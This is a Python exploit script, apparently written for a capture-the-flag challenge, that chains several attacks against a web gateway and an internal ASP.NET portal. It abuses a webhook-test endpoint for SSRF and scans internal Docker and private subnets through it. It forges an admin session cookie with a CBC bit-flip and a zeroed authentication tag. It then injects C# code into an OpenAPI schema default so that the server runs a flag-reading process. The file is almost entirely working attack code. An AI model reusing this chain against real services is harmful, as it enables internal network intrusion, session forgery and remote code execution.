import argparse
import base64
import concurrent.futures
import ipaddress
import json
import random
import string
import sys
import urllib.parse

import requests


DEFAULT_BASE = "http://chall.blackpinker.com:20483"
PORTAL_COOKIE = ".AspNetCore.Portal"


def b64u_decode(value):
    value = urllib.parse.unquote(value)
    return bytearray(base64.urlsafe_b64decode(value + "=" * (-len(value) % 4)))


def b64u_encode(data):
    return base64.urlsafe_b64encode(bytes(data)).decode().rstrip("=")


def ip_to_decimal(ip):
    return str(int(ipaddress.IPv4Address(ip)))


def create_gateway_user(base):
    suffix = "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(10))
    username = f"u{suffix}"
    password = "Password123!"
    r = requests.post(
        f"{base.rstrip('/')}/api/signup",
        json={"username": username, "email": f"{username}@example.com", "password": password},
        timeout=5,
    )
    r.raise_for_status()
    return username, password


def direct_url(ip, path):
    return f"http://{ip}.nip.io:8080{path}"


def webhook(base, url, method="GET", headers=None, body="", timeout=4):
    webhook_url = f"{base.rstrip('/')}/api/webhooks/test"
    payload = {"url": url, "method": method, "headers": headers or {}, "body": body, "timeout": timeout}
    r = requests.post(webhook_url, json=payload, timeout=timeout + 8)
    try:
        return r.status_code, r.json()
    except json.JSONDecodeError:
        return r.status_code, {"raw": r.text}


def portal_request(base, ip, path, method="GET", headers=None, body="", timeout=1):
    _status, data = webhook(base, direct_url(ip, path), method, headers, body, timeout=timeout)
    return data


def probe_portal(base, ip, timeout=1):
    return portal_request(base, ip, "/api/me", timeout=timeout)


def get_moderator_cookie(base, ip):
    data = probe_portal(base, ip, timeout=4)
    if "moderator" not in json.dumps(data):
        raise RuntimeError(f"{ip} does not look like the portal: {data}")
    set_cookie = data.get("headers", {}).get("Set-Cookie", "")
    for part in set_cookie.split(";"):
        if part.strip().startswith(PORTAL_COOKIE + "="):
            return part.strip().split("=", 1)[1]
    raise RuntimeError(f"portal responded but did not return {PORTAL_COOKIE}: {data}")


def forge_admin_cookie(cookie):
    data = b64u_decode(cookie)

    # DataProtection AES-CBC-HMAC payload: magic(4) + key id(16) + iv(16) + ciphertext + hmac(32).
    # TicketSerializer plaintext has "admin=false" at offset 161, so "false" begins at 167.
    header_len = 4 + 16 + 16
    plaintext_offset = 167
    old = b"false"
    new = b"true;"
    block = plaintext_offset // 16
    pos = plaintext_offset % 16
    previous_cipher_block = header_len + (block - 1) * 16
    for i, (a, b) in enumerate(zip(old, new)):
        data[previous_cipher_block + pos + i] ^= a ^ b

    # Vulnerable Microsoft.AspNetCore.DataProtection 10.0.6 accepts forged payloads with a zeroed tag.
    data[-32:] = b"\x00" * 32
    return b64u_encode(data)


def preview_payload():
    injected_default = (
        '"; var p=global::\\u0053ystem.\\u0044iagnostics.\\u0050rocess.'
        'Start("/\\u0072ead"+"fl"+"ag"); p.\\u0057aitForExit(2000); //'
    )
    return {
        "connectorName": "Partner Inventory",
        "environment": "staging",
        "ownerEmail": "integrations@example.test",
        "openApi": {
            "openapi": "3.1.0",
            "info": {"title": "Partner Inventory", "version": "1.0.0"},
            "paths": {
                "/items": {
                    "get": {
                        "responses": {
                            "200": {
                                "description": "ok",
                                "content": {
                                    "application/json": {
                                        "schema": {"$ref": "#/components/schemas/CatalogItem"}
                                    }
                                },
                            }
                        }
                    }
                }
            },
            "components": {
                "schemas": {
                    "CatalogItem": {
                        "type": "object",
                        "properties": {
                            "sku": {"type": "string", "default": injected_default},
                            "name": {"type": "string"},
                        },
                    }
                }
            },
        },
    }


def run_exploit(base, ip):
    moderator = get_moderator_cookie(base, ip)
    admin = forge_admin_cookie(moderator)
    body = json.dumps(preview_payload(), separators=(",", ":"))
    headers = {"Content-Type": "application/json", "Cookie": f"{PORTAL_COOKIE}={admin}"}
    status, data = webhook(base, direct_url(ip, "/api/admin/sdk/preview"), "POST", headers, body, timeout=30)
    print(json.dumps(data, indent=2))
    text = json.dumps(data)
    if "HCMUS" in text or "flag{" in text:
        return True
    print(f"[!] exploit returned HTTP wrapper status {status}, but no obvious flag marker", file=sys.stderr)
    return False


def print_top_cases(base, ip):
    data = portal_request(base, ip, "/api/cases", timeout=4)
    if "body" not in data:
        print(json.dumps(data, indent=2))
        raise RuntimeError(f"{ip} did not return /api/cases")
    cases = json.loads(data["body"])
    for case in cases[:3]:
        print(f"{case['id']} - {case['customer']} - {case['signal']} - {case['priority']}")


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("ip", nargs="?", help="internal portal IPv4, for example 172.20.0.3")
    parser.add_argument("--base", default=DEFAULT_BASE, help="public gateway base URL")
    parser.add_argument("--probe", action="store_true", help="only probe the supplied IP")
    parser.add_argument("--scan-small", action="store_true", help="try a small list of common Docker IPs")
    parser.add_argument("--scan-subnet", help="scan a CIDR, for example 172.29.0.0/24")
    parser.add_argument("--scan-docker", action="store_true", help="scan common Docker /24 subnets in 172.16.0.0/12")
    parser.add_argument("--scan-common", action="store_true", help="scan common RFC1918 container subnets")
    parser.add_argument("--workers", type=int, default=16, help="parallel scanner workers")
    parser.add_argument("--exploit-flag", action="store_true", help="try the admin SDK preview chain instead of printing top cases")
    args = parser.parse_args()
    if args.scan_small:
        candidates = []
        for a in range(16, 32):
            for b in range(0, 6):
                for c in range(2, 6):
                    candidates.append(f"172.{a}.{b}.{c}")
        for ip in candidates:
            try:
                data = probe_portal(args.base, ip, timeout=1)
            except Exception:
                continue
            if "moderator" in json.dumps(data) or "Operations" in json.dumps(data):
                print(ip)
                print(json.dumps(data, indent=2))
                return
        print("not found")
        return

    if args.scan_subnet:
        network = ipaddress.ip_network(args.scan_subnet, strict=False)

        def scan_one(address):
            ip = str(address)
            try:
                data = probe_portal(args.base, ip, timeout=1)
            except Exception:
                return None
            text = json.dumps(data)
            if "moderator" in text or "Operations" in text or PORTAL_COOKIE in text:
                return ip, data
            return None

        with concurrent.futures.ThreadPoolExecutor(max_workers=args.workers) as pool:
            futures = [pool.submit(scan_one, address) for address in network.hosts()]
            for future in concurrent.futures.as_completed(futures):
                result = future.result()
                if result:
                    ip, data = result
                    print(ip)
                    print(json.dumps(data, indent=2))
                    return
        print("not found")
        return

    if args.scan_docker:
        candidates = []
        for a in range(16, 32):
            for b in range(0, 256):
                for c in range(1, 7):
                    candidates.append(f"172.{a}.{b}.{c}")

        counters = {"timeout": 0, "refused": 0, "noroute": 0, "other": 0}

        def scan_one(ip):
            try:
                data = probe_portal(args.base, ip, timeout=0.75)
            except Exception as exc:
                return ip, "local-error", str(exc)
            text = json.dumps(data)
            if "moderator" in text or "Operations" in text or PORTAL_COOKIE in text:
                return ip, "found", data
            error = str(data.get("error", text))
            if "Connection refused" in error:
                return ip, "refused", error
            if "No route to host" in error:
                return ip, "noroute", error
            if "timed out" in error or "ConnectTimeout" in error or "Read timed out" in error:
                return ip, "timeout", error
            return ip, "other", error

        with concurrent.futures.ThreadPoolExecutor(max_workers=args.workers) as pool:
            futures = [pool.submit(scan_one, ip) for ip in candidates]
            for index, future in enumerate(concurrent.futures.as_completed(futures), 1):
                ip, kind, data = future.result()
                if kind == "found":
                    print(ip)
                    print(json.dumps(data, indent=2))
                    return
                if kind in counters:
                    counters[kind] += 1
                else:
                    counters["other"] += 1
                if kind in {"refused", "noroute", "other"}:
                    print(f"{kind:7} {ip} {str(data).splitlines()[0][:120]}", flush=True)
                if index % 200 == 0:
                    print(f"checked={index}/{len(candidates)} {counters}", flush=True)
        print(f"not found {counters}")
        return

    if args.scan_common:
        candidates = []
        # Docker/Compose style.
        for a in range(16, 32):
            for b in range(0, 64):
                for c in range(2, 8):
                    candidates.append(f"172.{a}.{b}.{c}")
        # Podman/Kubernetes/CTF instancer style.
        for a in range(0, 256):
            for b in range(0, 4):
                for c in range(2, 8):
                    candidates.append(f"10.{a}.{b}.{c}")
        # Local bridge style.
        for b in range(0, 256):
            for c in range(2, 8):
                candidates.append(f"192.168.{b}.{c}")

        def scan_one(ip):
            try:
                data = probe_portal(args.base, ip, timeout=1)
            except Exception:
                return None
            text = json.dumps(data)
            if "moderator" in text or "Operations" in text or PORTAL_COOKIE in text:
                return ip, data
            return None

        print(f"scanning {len(candidates)} candidates with {args.workers} workers...", flush=True)
        with concurrent.futures.ThreadPoolExecutor(max_workers=args.workers) as pool:
            futures = [pool.submit(scan_one, ip) for ip in candidates]
            for index, future in enumerate(concurrent.futures.as_completed(futures), 1):
                result = future.result()
                if result:
                    ip, data = result
                    print(ip)
                    print(json.dumps(data, indent=2))
                    return
                if index % 200 == 0:
                    print(f"checked={index}/{len(candidates)}", flush=True)
        print("not found")
        return

    if not args.ip:
        parser.error("ip is required unless --scan-small is used")

    if args.probe:
        print(json.dumps(probe_portal(args.base, args.ip, timeout=1), indent=2))
        return

    if args.exploit_flag:
        run_exploit(args.base, args.ip)
    else:
        print_top_cases(args.base, args.ip)


if __name__ == "__main__":
    main()
